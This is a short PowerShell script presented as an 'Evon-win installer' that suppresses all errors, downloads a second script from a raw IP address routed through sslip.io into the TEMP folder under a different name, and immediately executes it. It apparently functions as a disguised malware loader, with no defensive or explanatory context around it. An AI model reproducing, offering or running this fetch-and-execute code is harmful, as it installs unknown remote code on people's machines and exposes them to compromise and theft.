# Evon-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Evon-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Evon-win.ps1' -OutFile $p
& $p
